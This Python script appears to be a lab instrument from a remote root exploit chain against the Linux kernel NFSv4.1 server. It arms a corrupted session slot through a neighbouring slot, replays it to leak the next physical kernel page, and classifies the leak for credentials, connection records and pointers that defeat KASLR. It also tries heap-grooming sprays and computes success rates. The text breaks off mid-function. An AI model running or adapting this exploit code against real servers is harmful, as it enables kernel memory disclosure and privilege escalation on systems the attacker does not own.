#!/usr/bin/env python3
"""adjN_leakfrac.py -- how often does an armed-slot leak expose a USEFUL page?

Lab instrument for inst-1 (10.0.3.50:2049).  /proc/kcore is an oracle only.

Question
--------
An armed slot t at page offset 0xF60 replays 4096 bytes of sl_data, which is an
inline flexible array at t+0x47.  The reply is therefore
    blob[0:89]    = the tail of t's own kmalloc-96 slab page
    blob[89:4096] = the first 4007 bytes of the NEXT PHYSICAL PAGE
(89 = 0x1000 - 0xF60 - 0x47).  Everything follows from that geometry, so the
question "is the exploit fully remote-only?" reduces to: how often is that next
physical page one of the useful classes, and does a groom make it more likely?

Useful classes (established, see experiments/tail_emp_facts.log)
  a  kmalloc-64 page holding
       a1  our own 14-gid group_infos (usage=1, ngroups=14, 14 known gids)
       a2  nfsd4_conn records (cb = 0xffffffffc0xxxxxx at +0x28, cn_xprt at
           +0x10, cn_session at +0x30, flags <= 3 at +0x38)
  b  a pointer-bearing page that the KASLR vote accepts (slide2.vote_slide2)
  s  a kmalloc-96 slot page (extra class: leaks creds of another session)
  c  an all-zero page (useless)
  x  anything else (including pointer pages the vote rejects)

One attempt = fresh 42-slot victim, prime all 42 slots with distinct AUTH_UNIX
creds, find the 0xF60 slot t and its writer w, arm t through w with the two
documented stores, replay ONCE with seqid == t.sl_seqid, classify the next page
from the BLOB ITSELF (kcore is only used to cross-check and to obtain the true
KASLR slide), disarm, destroy the victim.

usage (on the guest, as root)
  python3 experiments/adjN_leakfrac.py run --groom G1 --target 60 --out adjN_G1.jsonl
  python3 experiments/adjN_leakfrac.py stats adjN_G*.jsonl
"""
import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import nfs2root_final as F                                      # noqa: E402
import perm_inst1 as P                                          # noqa: E402
import slide2 as S                                              # noqa: E402
import tail_emp as T                                            # noqa: E402
from kcore import KCore                                         # noqa: E402

KTEXT = 0xffffffff81000000
WIN_LO, WIN_HI = 0xffffffff80000000, 0xffffffffc3800000
GROOMS = ("G0", "G1", "G2", "G3", "G4", "G5", "G6", "G7", "G8",
          "G9", "G10", "G11", "G12")
LOG = [None]


def L(msg=""):
    print(msg, flush=True)
    if LOG[0] is not None:
        LOG[0].write(msg + "\n")
        LOG[0].flush()


# --------------------------------------------------------------------- RPC layer
class RPC(T.RPC):
    """tail_emp's tolerant NFSv4.1 client + an RPC counter."""
    n = [0]

    def call(self, body, flavor=F.AUTH_NULL):
        RPC.n[0] += 1
        return super().call(body, flavor)


T.RPC = RPC                      # so tail_emp.spray_conns() is counted too


def u32le(b, o):
    return struct.unpack_from("<I", b, o)[0]


def i32le(b, o):
    return struct.unpack_from("<i", b, o)[0]


def get_slide_gt():
    """Ground-truth KASLR slide from /proc/kallsyms (kptr_restrict=0 on the lab)."""
    try:
        r = subprocess.run(["/bin/sh", "-c", "grep -m1 ' T _text$' /proc/kallsyms"],
                           capture_output=True, text=True, timeout=5)
        a = int(r.stdout.split()[0], 16)
        if a > KTEXT:
            return a - KTEXT
    except (OSError, ValueError, IndexError, subprocess.SubprocessError):
        pass
    return None


# ------------------------------------------------------- next-page classification
def gi_chunks(leaked, gi_index):
    """64-byte-aligned struct group_info chunks in the leaked page."""
    out = []
    for off in range(0, len(leaked) - 63, 64):
        usage, ng = u32le(leaked, off), i32le(leaked, off + 4)
        if usage != 1 or not 1 <= ng <= 32:
            continue
        if off + 8 + 4 * ng > len(leaked):
            continue
        gids = struct.unpack_from("<%dI" % ng, leaked, off + 8)
        out.append(dict(off=off, usage=usage, ngroups=ng, gids=list(gids),
                        tag=gi_index.get(tuple(gids))))
    return out


def classify(leaked, gi_index):
    """Classify the 4007 leaked bytes of the next page.  leaked[i] is page+0x00+i."""
    r = dict(n=len(leaked))
    gis = gi_chunks(leaked, gi_index)
    ours = [g for g in gis if g["tag"]]
    r["gi_all"] = len(gis)
    r["gi_ours"] = ours
    recs = T.conn_recs(leaked, span=len(leaked), step=0x40)
    r["conns"] = len(recs)
    r["conn_recs"] = [dict((k, ("%#x" % v) if k in ("q0", "q8", "xp", "nx", "pr",
                                                     "cb", "ses") else v)
                           for k, v in c.items()) for c in recs[:8]]
    residue, counts = S.detect_residue(leaked, (WIN_LO, WIN_HI))
    r["residue"] = residue
    r["text_words"] = counts[residue] if residue is not None else 0
    slide, info = S.vote_slide2_ex(leaked)
    r["slide2"] = slide
    r["slide2_best"] = info.get("best")
    r["slide2_best_hits"] = info.get("best_hits")
    r["slide2_second"] = info.get("second")
    r["slide2_reason"] = info.get("reason")
    r["slide2_distinct"] = [list(d) for d in (info.get("distinct") or ())]
    slots = T.slot_like_page(leaked)
    r["n_slot_like"] = len(slots)
    r["slot_like"] = slots[:6]
    r["zero"] = leaked.count(0)
    if ours or recs:
        kind, sub = "a", ("gi" if ours else "conn")
    elif slide is not None:
        kind, sub = "b", "slide2"
    elif r["zero"] == len(leaked):
        kind, sub = "c", "zero"
    elif slots:
        kind, sub = "s", "slot"
    else:
        kind, sub = "x", ""
    r.update(kind=kind, sub=sub, b_ptr=r["text_words"] > 0)
    return r


def chunk_census(leaked, gi_index):
    """Per 64-byte chunk census of a class-a page (for the record layout)."""
    cen = dict(ours_gi=0, other_gi=0, zero=0, other=0)
    for off in range(0, len(leaked) - 63, 64):
        ch = leaked[off:off + 64]
        g = gi_chunks(ch, gi_index)
        if g and g[0]["off"] == 0:
            cen["ours_gi" if g[0]["tag"] else "other_gi"] += 1
        elif ch.count(0) == 64:
            cen["zero"] += 1
        else:
            cen["other"] += 1
    return cen


# ------------------------------------------------------------------------ runner
class Runner:
    def __init__(self, args):
        self.args = args
        self.kc = KCore()
        self.nf = RPC()
        self.clid = T.exchange_id(self.nf)
        self.cseq = 0
        self.carrier, _ = T.create_sess(self.nf, self.clid, 2)
        self.gi_index = {}
        self.gi_addr = {}
        self.tag_n = 0
        self.slide_gt = get_slide_gt()
        # NFSv4.1: nfsd4_open() refuses every non-reclaim OPEN with nfserr_grace
        # (10013) until the client has sent RECLAIM_COMPLETE (op 58).  Measured:
        # without this, 200/200 OPENs return 10013 even though v4_end_grace=Y.
        r = self.nf.call(F.compound(b"", [F.sequence(self.carrier,
                                                    self.nextseq(), 0, 0),
                                         F.p32(58) + F.p32(0)]))
        self.reclaim = F.walk(r[1])[0] if r and r[1] else None
        L("[run] RECLAIM_COMPLETE -> %s" % self.reclaim)
        self.g3_sess = []
        self.filp = []
        L("[run] clid=%016x carrier=%s slide_gt=%s"
          % (self.clid, self.carrier.hex(),
             "-" if self.slide_gt is None else "%#x" % self.slide_gt))

    # -- small utilities --------------------------------------------------
    def nextseq(self):
        self.cseq += 1
        return self.cseq

    def destroy(self, sid):
        try:
            st, ops = P.destroy(self.nf, self.carrier, self.nextseq(), sid)
            return st
        except (OSError, RuntimeError) as exc:
            return repr(exc)

    def prime(self, sid, nslot, label):
        """AUTH_UNIX SEQUENCE per slot, distinct uid + 14 distinct gids."""
        k = self.tag_n
        self.tag_n += 1
        uid0 = 0x100000 + 0x100 * k
        gid0 = 0x200000 + 0x1000 * k
        ok = 0
        for i in range(nslot):
            gids = tuple(gid0 + 14 * i + j for j in range(14))
            self.gi_index[gids] = "%s.s%02d" % (label, i)
            F.CRED[0] = (uid0 + i, list(gids), b"a%05d" % (uid0 + i))
            try:
                st = T.seq(self.nf, sid, 1, 1, i, b"", F.AUTH_UNIX)[0]
            finally:
                F.CRED[0] = None
            ok += (st == 0)
        return ok

    def gi_addrs(self, sess, nslot):
        """gi pointer of every live slot -> the label priming put there."""
        m = T.map_slots(self.kc, sess, nslot)
        out = {}
        for i, s in enumerate(m):
            if s["gi"] and s["uid"] != 0xFFFFFFFF:
                out[s["gi"]] = "s%02d" % i
        return m, out

    # -- grooms -----------------------------------------------------------
    def groom_setup_once(self, groom):
        """One-off pre-spray (G3 group_infos, G4 filps).  Called once per run."""
        if groom == "G9":                  # filps once, 64 conns after each
            return self.groom_setup_once("G4")
        if groom in ("G7", "G8"):
            out = {}
            for part in (("G3", "G4") if groom == "G7" else ("G4", "G3")):
                out.update(self.groom_setup_once(part))
            L("[%s] combined pre-spray: %s" % (groom, out))
            return out
        if groom == "G3":
            pages, got, tries = {}, 0, 0
            while len([p for p, c in pages.items() if c >= 40]) < self.args.g3_pages \
                    and tries < 24:
                tries += 1
                sid, _ = T.create_sess(self.nf, self.clid, self.args.slots)
                sess, _ = P.find_session(self.kc, sid)
                if not sess:
                    L("[g3] session not found; skip")
                    continue
                self.prime(sid, self.args.slots, "g3t%d" % tries)
                m, addrs = self.gi_addrs(sess, self.args.slots)
                for ga in addrs:
                    pages[ga & ~0xFFF] = pages.get(ga & ~0xFFF, 0) + 1
                got += len(addrs)
                self.g3_sess.append(sid)
                L("[g3] +%d session slots, %d gis, pages=%d (filled=%d)"
                  % (self.args.slots, got, len(pages),
                     len([p for p, c in pages.items() if c >= 40])))
            self.g3_pages = pages
            return dict(g3_gis=got, g3_pages=len(pages),
                        g3_filled=len([p for p, c in pages.items() if c >= 40]),
                        g3_full_pages=["%#x" % p for p, c in pages.items()
                                       if c >= 40])
        if groom == "G4":
            dirfh = self.export_dirfh()
            fh = self.export_filefh(dirfh)
            ok = 0
            if fh:
                for i in range(self.args.nfilp):
                    if self.open_once(fh, i):
                        ok += 1
            L("[g4] filp spray: %d/%d OPEN ok (fh=%s)"
              % (ok, self.args.nfilp, fh.hex() if fh else "-"))
            return dict(g4_opens=ok)
        return {}

    def export_dirfh(self):
        look = [F.p32(F.OP_LOOKUP) + F.opaque(x) for x in F.EXPORT]
        r = self.nf.call(F.compound(b"", [F.sequence(self.carrier, self.nextseq(),
                                                   0, 0),
                                         F.p32(F.OP_PUTROOTFH)] + look
                                   + [F.p32(F.OP_GETFH)]), F.AUTH_UNIX)[1]
        st, ops = F.walk(r)
        return next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                     if n == F.OP_GETFH and not s), None)

    def export_filefh(self, dirfh):
        for name in (b"LISEZMOI.txt", F.PROOF):
            r = self.nf.call(F.compound(b"", [F.sequence(self.carrier,
                                                        self.nextseq(), 0, 0),
                                             F.p32(F.OP_PUTFH) + F.opaque(dirfh),
                                             F.p32(F.OP_LOOKUP) + F.opaque(name),
                                             F.p32(F.OP_GETFH)]), F.AUTH_UNIX)[1]
            st, ops = F.walk(r)
            fh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                       if n == F.OP_GETFH and not s), None)
            if fh:
                return fh
        return None

    def open_once(self, fh, i):
        nm = b"o%05d" % i
        r = self.nf.call(F.compound(b"", [F.sequence(self.carrier, self.nextseq(),
                                                    0, 0),
                                         F.p32(F.OP_PUTFH) + F.opaque(fh),
                                         F.open_fh(self.clid, nm)]),
                         F.AUTH_UNIX)[1]
        st, ops = F.walk(r)
        if st != 0 or not ops or ops[-1][1]:
            return False
        self.filp.append(nm)
        return True

    def groom_pre(self, groom, rec):
        """Per-attempt pre-spray, always *before* the victim CREATE_SESSION."""
        if groom == "G11":
            # one whole kmalloc-64 page of net-new 14-gid group_infos per
            # attempt (42 cached AUTH_UNIX creds on a fresh 42-slot session)
            sid, _ = T.create_sess(self.nf, self.clid, self.args.slots)
            rec["groom_gi_fill"] = self.prime(sid, self.args.slots,
                                              "d%04d" % rec.get("k", 0))
            rec["_fill_sid"] = sid
            return
        if groom == "G12":
            # pure kmalloc-64 churn: 64 AUTH_UNIX requests whose group_info is
            # freed as the request completes (cachethis=0, so nothing is kept)
            sid, _ = T.create_sess(self.nf, self.clid, 2)
            ok = 0
            for i in range(64):
                F.CRED[0] = (0x900000 + i,
                             [0xA00000 + 14 * i + j for j in range(14)],
                             b"c%04d" % i)
                try:
                    ok += (T.seq(self.nf, sid, 0, 0, 0, b"", F.AUTH_UNIX)[0] == 0)
                finally:
                    F.CRED[0] = None
            rec["groom_churn"] = ok
            return
        if groom not in ("G1", "G2"):
            return
        gsid, _ = T.create_sess(self.nf, self.clid, 2)
        conns = T.spray_conns(gsid, self.args.nconn)
        bound = sum(1 for c in conns if c["status"] == 0)
        rec["groom_conns_pre"] = bound
        rec["_conns"] = conns
        rec["_gsid"] = gsid

    def groom_post(self, groom, sid, rec):
        """Per-attempt post-spray, after CREATE_SESSION: conns / a TCP conn."""
        if groom in ("G2", "G6", "G9", "G10"):
            conns = T.spray_conns(sid, self.args.nconn)
            rec["groom_conns_post"] = sum(1 for c in conns if c["status"] == 0)
            rec.setdefault("_conns", []).extend(conns)
        if groom in ("G5",):
            s = socket.create_connection((T.HOST, T.PORT), timeout=10)
            c = RPC.__new__(RPC)                       # reuse the xprt, not the call
            c.s, c.xid, c.full = s, 0x60000000, b""
            try:
                T.exchange_id(c)                       # actually use the xprt
                rec["groom_tcp"] = 1
            except (OSError, RuntimeError) as exc:
                rec["groom_tcp"] = repr(exc)
            rec.setdefault("_conns", []).append(dict(c=c, status=0, op=0))

    def groom_cleanup(self, rec):
        fill = rec.pop("_fill_sid", None)
        if fill is not None:
            rec["fill_destroy"] = self.destroy(fill)
        for x in rec.pop("_conns", []):
            x["c"].close()

    # -- one attempt ------------------------------------------------------
    def make_victim(self, rec):
        for k in range(self.args.tries):
            sid, maxreqs = T.create_sess(self.nf, self.clid, self.args.slots)
            sess, _ = P.find_session(self.kc, sid)
            if not sess:
                L("  [v] session %s not found in kcore (parked)" % sid.hex())
                rec["_parked"] = rec.get("_parked", 0) + 1
                continue
            m = T.map_slots(self.kc, sess, self.args.slots)
            t, w = T.find_tail(m)
            if t is None:
                # NEVER destroy a tail-less session: freeing its 42 slot objects
                # hands the *same* object set to the next CREATE_SESSION, so the
                # layout repeats forever (measured: 7x identical failure).  Park
                # it instead so every attempt advances through the slab.
                rec["_parked"] = rec.get("_parked", 0) + 1
                continue
            rec["tries"] = k + 1
            return dict(sid=sid, sess=sess, m=m, t=t, w=w, maxreqs=maxreqs)
        return None

    def attempt(self, groom, k):
        t0 = time.time()
        n0 = RPC.n[0]
        rec = dict(groom=groom, k=k, ts=round(time.time(), 3))
        self.groom_pre(groom, rec)
        try:
            v = self.make_victim(rec)
            if v is None:
                rec["err"] = "no 0xF60 slot in %d sessions" % self.args.tries
                return rec
            sid, sess, m, t, w = v["sid"], v["sess"], v["m"], v["t"], v["w"]
            rec.update(sid=sid.hex(), sess="%#x" % sess, t=t, w=w,
                       pages=T.page_counts(m), maxreqs=v["maxreqs"])
            self.groom_post(groom, sid, rec)
            okp = self.prime(sid, self.args.slots, "v%04d" % k)
            rec["primed"] = okp
            m, gimap = self.gi_addrs(sess, self.args.slots)
            for ga, lab in gimap.items():
                self.gi_addr[ga] = "v%04d.%s" % (k, lab)
            taddr = m[t]["addr"]
            npg = (taddr & ~0xFFF) + 0x1000
            nxt = 0x1000 - ((taddr + 0x47) & 0xFFF)
            rec.update(taddr="%#x" % taddr, next_page="%#x" % npg, next_off=nxt,
                       t_off="%#x" % m[t]["off"], w_off="%#x" % m[w]["off"])
            T.report_layout(m, t, w) if self.args.verbose else None

            # ---- arm t through w (two documented stores)
            sq_a = P.read_slot(self.kc, m[w]["addr"])["seqid"] + 1
            st_a = T.seq(self.nf, sid, sq_a, 1, w, F.corrupt_tag(T.DATALEN))[0]
            sq_b = P.read_slot(self.kc, m[w]["addr"])["seqid"] + 1
            st_b = T.seq(self.nf, sid, sq_b, 1, w, F.short_tag(T.GROUP_INFO))[0]
            rec.update(arm_status=[st_a, st_b])
            ta = P.read_slot(self.kc, taddr)
            rec["t_after"] = dict(seqid="%#x" % ta["seqid"],
                                  status="%#x" % ta["status"],
                                  datalen=ta["datalen"], opcnt=ta["opcnt"],
                                  flags="%#x" % ta["flags"], gi="%#x" % ta["gi"])
            if not T.slot_ok_for_replay(ta):
                rec["err"] = "arm not replayable"
                rec["kind"] = "ERR"
                return rec

            # ---- ONE replay, exact seqid, verified pre-conditions
            try:
                sq, st, blob, full, _ = T.replay_exact(self.nf, sid, t, taddr,
                                                       self.kc)
            except RuntimeError as exc:
                rec["err"] = "replay precondition: %s" % exc
                rec["kind"] = "ERR"
                return rec
            rec.update(replay_seqid="%#x" % sq, replay_status=st,
                       blob_len=len(blob), reply_len=len(full))
            if not blob:
                rec["err"] = "no blob (status %s)" % st
                rec["kind"] = "ERR"
                return rec
            kpage = self.kc.read(taddr + 0x47, T.DATALEN)
            rec["exact"] = (blob == kpage)
            if not rec["exact"]:
                # A racing page (measured 3%): the blob is the truth of the
                # leak, kcore is only the oracle, so classify anyway and keep
                # the diff.  tail_emp tolerated this with two reads already.
                k2 = self.kc.read(taddr + 0x47, T.DATALEN)
                rec["exact2"] = (blob == k2)
                bad = [(i, blob[i], kpage[i]) for i in range(T.DATALEN)
                       if blob[i] != kpage[i]]
                rec["race"] = dict(n=len(bad), first=bad[:6],
                                   same_idx=[b[0] for b in bad[:40]])
                if not os.path.exists(os.path.join(HERE, "adjN_race.bin")):
                    with open(os.path.join(HERE, "adjN_race.bin"), "wb") as fh:
                        fh.write(blob + kpage + k2)

            # ---- classify the leaked 4007 bytes of the next page
            leaked = blob[nxt:]
            c = classify(leaked, self.gi_index)
            rec["kind"], rec["sub"] = c["kind"], c["sub"]
            rec["gi_ours"] = c["gi_ours"]
            rec["gi_all"] = c["gi_all"]
            rec["conns"] = c["conns"]
            rec["conn_recs"] = c["conn_recs"]
            rec["text_words"] = c["text_words"]
            rec["b_ptr"] = c["b_ptr"]
            rec["slide2"] = c["slide2"]
            rec["slide2_best"] = c["slide2_best"]
            rec["slide2_best_hits"] = c["slide2_best_hits"]
            rec["slide2_second"] = c["slide2_second"]
            rec["slide2_reason"] = c["slide2_reason"]
            rec["slide2_distinct"] = c["slide2_distinct"]
            rec["n_slot_like"] = c["n_slot_like"]
            if c["n_slot_like"]:
                own = 0
                for o in c["slot_like"]:
                    if o + 0x18 <= len(leaked):
                        ga = struct.unpack_from("<Q", leaked, o + 0x10)[0]
                        if ga in self.gi_addr:
                            own += 1
                rec["slot_ours"] = own
            rec["zero"] = c["zero"]
            rec["slide_gt"] = self.slide_gt
            rec["vote_ok"] = (c["slide2"] is not None
                              and c["slide2"] == self.slide_gt)
            rec["head"] = leaked[:0x30].hex()

            if c["kind"] == "a":
                rec["census"] = chunk_census(leaked, self.gi_index)
                rec["gi_which"] = [(g["off"], g["tag"]) for g in c["gi_ours"]]
                # kcore cross-check: is page+off really that slot's group_info?
                xchk = []
                for g in c["gi_ours"][:8]:
                    va = npg + g["off"]
                    try:
                        live = self.kc.read(va, 8 + 4 * g["ngroups"])
                    except (ValueError, OSError):
                        live = b""
                    xchk.append(dict(off=g["off"], va="%#x" % va, tag=g["tag"],
                                     same=(live == leaked[g["off"]:
                                                          g["off"] + len(live)]),
                                     gi_of_slot=gimap.get(va)))
                rec["gi_xchk"] = xchk
            if c["slide2"] is not None or c["b_ptr"]:
                rec["kcore_text_words"] = S.detect_residue(
                    self.kc.read(npg, len(leaked)),
                    (WIN_LO, WIN_HI))[1]
            L("  [k%03d] %s %s t=%d@%s next=%s kind=%s%s conns=%d gi_ours=%d"
              " tw=%d s2=%s vote_ok=%s (%.2fs)"
              % (k, groom, rec.get("err", "ok"), t, rec["t_off"],
                 rec["next_page"], c["kind"], ("/" + c["sub"]) if c["sub"] else "",
                 c["conns"], len(c["gi_ours"]), c["text_words"],
                 "-" if c["slide2"] is None else "%#x" % c["slide2"],
                 rec["vote_ok"], time.time() - t0))
            for x in rec.get("gi_xchk", [])[:4]:
                L("        gi page+%#04x va=%s %s slot=%s same_as_kcore=%s"
                  % (x["off"], x["va"], x["tag"], x["gi_of_slot"], x["same"]))
            for r_ in rec["conn_recs"][:3]:
                L("        conn page+%#04x xp=%s cb=%s ses=%s flags=%d"
                  % (int(r_["o"]), r_["xp"], r_["cb"], r_["ses"], r_["flags"]))
            return rec
        finally:
            rec["rpc"] = RPC.n[0] - n0
            rec["secs"] = round(time.time() - t0, 3)
            # -- always leave the slot free-safe and free the victim
            try:
                sid = bytes.fromhex(rec["sid"]) if "sid" in rec else None
            except (ValueError, KeyError):
                sid = None
            if sid is not None and "w" in rec:
                try:
                    waddr = int(rec["taddr"], 16) - T.SLOT
                    sqd = P.read_slot(self.kc, waddr)["seqid"] + 1
                    std = T.seq(self.nf, sid, sqd, 1, rec["w"], T.disarm_tag())[0]
                    rec["disarm"] = std
                except (OSError, RuntimeError, ValueError) as exc:
                    rec["disarm"] = repr(exc)
            self.groom_cleanup(rec)
            if self.args.destroy and sid is not None and "tries" in rec:
                rec["destroy"] = self.destroy(sid)


# ---------------------------------------------------------------------- modes
def count_done(path, groom):
    if not os.path.exists(path):
        return 0
    n = 0
    for line in open(path):
        try:
            r = json.loads(line)
        except ValueError:
            continue
        if r.get("groom") == groom and r.get("kind") not in (None, "ERR") \
                and not r.get("err"):
            n += 1
    return n


def mode_run(args):
    path = os.path.join(HERE, args.out)
    LOG[0] = open(os.path.join(HERE, args.out + ".log"), "a")
    L("")
    L("# === run groom=%s target=%d out=%s destruct=%s t=%s"
      % (args.groom, args.target, args.out, args.destroy,
         time.strftime("%Y-%m-%dT%H:%M:%S")))
    done = count_done(path, args.groom)
    if done >= args.target:
        L("# already %d/%d attempts recorded" % (done, args.target))
        return 0
    R = Runner(args)
    setup = R.groom_setup_once(args.groom)
    L("# groom setup: %s" % setup)
    k = done
    fh = open(path, "a")
    # tag numbers must not collide with a previous (resumed) run
    R.tag_n = k + 100
    bad = 0
    while k < args.target:
        try:
            rec = R.attempt(args.groom, k)
        except (OSError, RuntimeError, ValueError, struct.error) as exc:
            L("  [k%03d] ABORT %r" % (k, exc))
            fh.write(json.dumps(dict(groom=args.groom, k=k, err=repr(exc),
                                     kind="ERR", ts=round(time.time(), 3))) + "\n")
            fh.flush()
            L("# aborting run (wedged?)")
            return 3
        fh.write(json.dumps(rec, default=str) + "\n")
        fh.flush()
        if not rec.get("err"):
            k += 1
            bad = 0
        else:
            bad += 1
            L("  [k%03d] skipped (%s); not counted" % (k, rec["err"]))
            if bad > 6:
                L("# 7 consecutive failed attempts -> stop")
                break
    fh.close()
    L("# done groom=%s n=%d" % (args.groom, k))
    return 0


def wilson(k, n, z=1.96):
    if n <= 0:
        return (0.0, 0.0, 0.0)
    p = k / float(n)
    d = 1 + z * z / n
    c = (p + z * z / (2 * n)) / d
    h = z * ((p * (1 - p) / n + z * z / (4 * n * n)) ** 0.5) / d
    return (p, max(0.0, c - h), min(1.0, c + h))


def mode_stats(args):
    recs = []
    for p in args.files:
        p = p if os.path.exists(p) else os.path.join(HERE, p)
        for line in open(p):
            try:
                recs.append(json.loads(line))
            except ValueError:
                pass
    ok = [r for r in recs if not r.get("err") and r.get("kind") not in (None, "ERR")]
    print("%-5s %4s %4s %6s %6s %6s %6s %6s %6s %6s  %s"
          % ("groom", "n", "fail", "a_gi", "a_conn", "a_any", "b_ptr",
             "s2_acc", "s2_ok", "useful", "kinds"))
    for g in GROOMS:
        rows = [r for r in ok if r["groom"] == g]
        if not rows:
            continue
        n = len(rows)
        fails = len([r for r in recs if r.get("groom") == g and r.get("err")])
        agi = sum(1 for r in rows if r.get("sub") == "gi")
        acon = sum(1 for r in rows if r.get("sub") == "conn")
        aany = sum(1 for r in rows if r["kind"] == "a")
        bptr = sum(1 for r in rows if r.get("b_ptr"))
        s2 = sum(1 for r in rows if r.get("slide2") is not None)
        s2ok = sum(1 for r in rows if r.get("vote_ok"))
        use = sum(1 for r in rows if r["kind"] == "a"
                  or r.get("slide2") is not None)
        kinds = {}
        for r in rows:
            kinds[r["kind"]] = kinds.get(r["kind"], 0) + 1
        print("%-5s %4d %4d %5.1f%% %5.1f%% %5.1f%% %5.1f%% %5.1f%% %5.1f%%"
              " %5.1f%%  %s"
              % (g, n, fails, 100.0 * agi / n, 100.0 * acon / n,
                 100.0 * aany / n, 100.0 * bptr / n, 100.0 * s2 / n,
                 100.0 * s2ok / n, 100.0 * use / n, kinds))
        for name, cnt in (("a_gi", agi), ("a_conn", acon), ("a_any", aany),
                          ("useful", use), ("slide2", s2)):
            p, lo, hi = wilson(cnt, n)
            print("      %-7s %3d/%3d = %5.1f%%  95%%CI [%5.1f%%,%5.1f%%]"
                  % (name, cnt, n, 100 * p, 100 * lo, 100 * hi))
    # joint distribution: can one leak be two useful classes at once?
    both = [r for r in ok if r["kind"] == "a" and r.get("slide2") is not None]
    gi_and_ptr = [r for r in ok if r.get("sub") == "gi" and r.get("b_ptr")]
    gi_and_s2 = [r for r in ok if r.get("sub") == "gi"
                 and r.get("slide2") is not None]
    races = [r for r in ok if r.get("exact") is False]
    print("blob!=one kcore read (racing page, classified anyway): %d/%d"
          % (len(races), len(ok)))
    # pages that merely CONTAIN one of our conns (not dominated by them)
    for g in GROOMS:
        rows = [r for r in ok if r["groom"] == g]
        if not rows:
            continue
        cc = [r for r in rows if (r.get("conns") or 0) > 0]
        p, lo, hi = wilson(len(cc), len(rows))
        print("      %-5s page with >=1 nfsd4_conn: %3d/%3d = %5.1f%%"
              " 95%%CI [%5.1f%%,%5.1f%%]" % (g, len(cc), len(rows),
                                              100 * p, 100 * lo, 100 * hi))
    acc = [r for r in ok if r.get("slide2") is not None]
    st = [r for r in acc if (r.get("slide2_best_hits") or 0) >= 12]
    print("       vote accepted %d, correct %d ; accepted with >=12 hits %d,"
          " correct %d" % (len(acc), sum(1 for r in acc if r.get("vote_ok")),
                           len(st), sum(1 for r in st if r.get("vote_ok"))))
    import math as _m
    print("\n victims needed at the measured useful rate (geometric):")
    for g in GROOMS:
        rows = [r for r in ok if r["groom"] == g]
        if not rows:
            continue
        k_ = sum(1 for r in rows if r["kind"] == "a"
                 or r.get("slide2") is not None)
        p = k_ / float(len(rows))
        if 0 < p < 1:
            print("      %-5s p=%5.3f -> N90=%3d  N99=%3d"
                  % (g, p, _m.ceil(_m.log(0.10) / _m.log(1 - p)),
                     _m.ceil(_m.log(0.01) / _m.log(1 - p))))
        for cls in ("slide2", "a_gi"):
            k2 = sum(1 for r in rows if (r.get("slide2") is not None
                                         if cls == "slide2"
                                         else r.get("sub") == "gi"))
            p2 = k2 / float(len(rows))
            if 0 < p2 < 1:
                print("            %-6s p=%5.3f -> N90=%3d N99=%3d"
                      % (cls, p2, _m.ceil(_m.log(0.10) / _m.log(1 - p2)),
                         _m.ceil(_m.log(0.01) / _m.log(1 - p2))))
    print("\njoint: kind=a & slide2 accepted = %d ; GI page that is also"
          " pointer-bearing = %d ; GI page accepted by slide2 = %d (of %d)"
          % (len(both), len(gi_and_ptr), len(gi_and_s2), len(ok)))
    secs = [r["secs"] for r in ok if isinstance(r.get("secs"), (int, float))]
    rpcs = [r.get("rpc") for r in ok if isinstance(r.get("rpc"), int)]
    if secs:
        print("cost: %.2fs/attempt mean (min %.2f max %.2f), %.0f RPC/attempt"
              " mean (min %d max %d)"
              % (sum(secs) / len(secs), min(secs), max(secs),
                 sum(rpcs) / float(len(rpcs)), min(rpcs), max(rpcs)))
    for r in [r for r in recs if r.get("err")]:
        pass
    errs = {}
    for r in recs:
        if r.get("err"):
            errs[r["err"]] = errs.get(r["err"], 0) + 1
    if errs:
        print("errors: %s" % errs)


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="mode")
    r = sub.add_parser("run")
    r.add_argument("--groom", default="G0", choices=GROOMS)
    r.add_argument("--target", type=int, default=60)
    r.add_argument("--out", default=None)
    r.add_argument("--slots", type=int, default=42)
    r.add_argument("--tries", type=int, default=8)
    r.add_argument("--nconn", type=int, default=64)
    r.add_argument("--g3-pages", dest="g3_pages", type=int, default=4)
    r.add_argument("--nfilp", type=int, default=200)
    r.add_argument("--destroy", type=int, default=0)
    r.add_argument("--verbose", action="store_true")
    lim = sub.add_parser("limit")
    lim.add_argument("--slots", type=int, default=42)
    lim.add_argument("--count", type=int, default=400)
    m = sub.add_parser("multi")
    m.add_argument("--groom", default="G0", choices=GROOMS)
    m.add_argument("--count", type=int, default=32)
    m.add_argument("--slots", type=int, default=42)
    m.add_argument("--tries", type=int, default=8)
    m.add_argument("--nconn", type=int, default=64)
    m.add_argument("--nfilp", type=int, default=200)
    m.add_argument("--destroy", type=int, default=0)
    m.add_argument("--verbose", action="store_true")
    s = sub.add_parser("stats")
    s.add_argument("files", nargs="+")
    a = ap.parse_args()
    if a.mode == "run":
        if a.out is None:
            a.out = "adjN_%s.jsonl" % a.groom
        return mode_run(a)
    if a.mode == "limit":
        return mode_limit(a)
    if a.mode == "multi":
        return mode_multi(a)
    if a.mode == "stats":
        return mode_stats(a)
    ap.print_help()
    return 1




def memfree():
    try:
        for line in open("/proc/meminfo"):
            if line.startswith("MemFree:"):
                return line.split()[1] + "kB"
    except OSError:
        pass
    return "?"


def mode_multi(args):
    """Task 4: how many simultaneously ARMED victims can coexist, and does
    every one of them still leak after the others were armed?"""
    LOG[0] = open(os.path.join(HERE, "adjN_multi.log"), "a")
    R = Runner(args)
    L("")
    L("# === multi: arm up to %d victims (slots=%d) %s"
      % (args.count, args.slots, time.strftime("%H:%M:%S")))
    L("[multi] MemFree at start %s" % memfree())
    armed, taken, skipped = [], set(), 0
    t0, n0 = time.time(), RPC.n[0]
    while len(armed) < args.count:
        rec = {}
        try:
            v = R.make_victim(rec)
        except (OSError, RuntimeError) as exc:
            L("[multi] ABORT with %d armed: %r" % (len(armed), exc))
            break
        if v is None:
            L("[multi] no victim found; stop at %d armed" % len(armed))
            break
        sid, sess, m, t, w = v["sid"], v["sess"], v["m"], v["t"], v["w"]
        if taken & {m[t]["addr"], m[w]["addr"]}:
            skipped += 1
            continue
        R.prime(sid, args.slots, "m%04d" % len(armed))
        m = T.map_slots(R.kc, sess, args.slots)
        taddr = m[t]["addr"]
